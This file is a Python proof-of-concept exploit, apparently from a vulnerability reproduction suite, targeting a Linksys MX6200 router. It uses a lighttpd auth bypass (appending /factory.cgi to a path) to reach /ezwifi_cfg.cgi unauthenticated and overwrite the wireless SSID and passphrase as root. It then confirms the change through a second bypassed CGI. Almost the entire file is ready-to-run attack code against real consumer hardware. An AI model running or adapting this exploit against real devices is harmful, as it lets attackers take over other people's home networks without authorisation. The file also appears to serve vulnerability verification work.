#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-ezwifi-unauth-syscfg - /ezwifi_cfg.cgi writes wireless syscfg
without its own auth check; reachable unauthenticated through the lighttpd
auth bypass (append /factory.cgi) (Linksys MX6200 1.0.14.216738).

ezwifi_cfg.cgi CMD=configure calls
    /etc/init.d/service_wifi/test_manual_setting.sh "$SSID2" "$PASS2" "$MODE2" ...
which does `syscfg set wl0_ssid $WL0_SSID` and `sysevent set wifi_config_changed`
as root.  The script has no credential check of its own (it relies on lighttpd
basic auth, which VULN-lt-auth-bypass removes).

Readback is over the wire: /sysinfo.cgi/factory.cgi (also via the bypass) prints
wifi_debug_suppliment.sh output which echoes `syscfg_get wl0_ssid` as
"SSID: <value>" for the ath0 interface.
"""
import argparse
import re
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target


def ssids(text):
    return re.findall(r"^SSID:\s*(\S+)\s*$", text, re.M)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="https://host:port (443 port)")
    ap.add_argument("--http-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "https")
    if scheme != "https":
        sys.stderr.write("this PoC needs the HTTPS port\n")
        return 2
    http_port = args.http_port or (port - 1)
    n = nonce()
    new_ssid = "RVWifi" + (n.replace("-", "") if n else "marker")[:24]
    print(f"target={args.target} host={host} https={port} http={http_port} nonce={n}")
    print(f"new_ssid={new_ssid!r}")

    checks = Checks()

    # plaintext nonce carrier
    st, j, _ = jnap(host, http_port, "core/GetDeviceInfo", {})
    checks.add("HTTP nonce carrier: unauth core/GetDeviceInfo over plain HTTP",
               st == 200 and (j or {}).get("result") == "OK",
               f"HTTP {st} result={(j or {}).get('result')}")

    # baseline wl0_ssid via the auth-bypassed sysinfo CGI
    st0, b0 = http_request(f"https://{host}:{port}/sysinfo.cgi/factory.cgi",
                           timeout=90)
    before = ssids(b0)
    checks.add("baseline: /sysinfo.cgi/factory.cgi shows current ath0 SSID",
               st0 == 200 and bool(before),
               f"HTTP {st0} ssids={before[:4]}")

    q = (f"CMD=configure&2ssid={new_ssid}&2passphrase=password1234&2mode=11n"
         f"&5ssid=RV5GTest&5passphrase=password1234&5mode=11n")

    # control: direct CGI without credentials is rejected
    st1, _ = http_request(f"https://{host}:{port}/ezwifi_cfg.cgi?{q}")
    checks.add("control: direct /ezwifi_cfg.cgi without credentials -> 401",
               st1 == 401, f"HTTP {st1}")

    # trigger: auth bypass + CMD=configure (script sleeps ~3s)
    st2, b2 = http_request(
        f"https://{host}:{port}/ezwifi_cfg.cgi/factory.cgi?{q}",
        timeout=60)
    checks.add("trigger: unauth ezwifi_cfg.cgi/factory.cgi ran configure -> 200",
               st2 == 200 and "settings received" in b2,
               f"HTTP {st2} body[:120]={b2[:120]!r}")

    # readback
    st3, b3 = http_request(f"https://{host}:{port}/sysinfo.cgi/factory.cgi",
                           timeout=90)
    after = ssids(b3)
    checks.add("readback: ath0 SSID now equals attacker-chosen value",
               st3 == 200 and new_ssid in after,
               f"HTTP {st3} ssids={after[:4]}")

    if checks.all_ok:
        finish("PASS",
               f"unauthenticated ezwifi_cfg.cgi/?CMD=configure via /factory.cgi bypass changed "
               f"wl0_ssid: sysinfo ath0 'SSID:' went {before[:1]} -> {new_ssid!r}")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
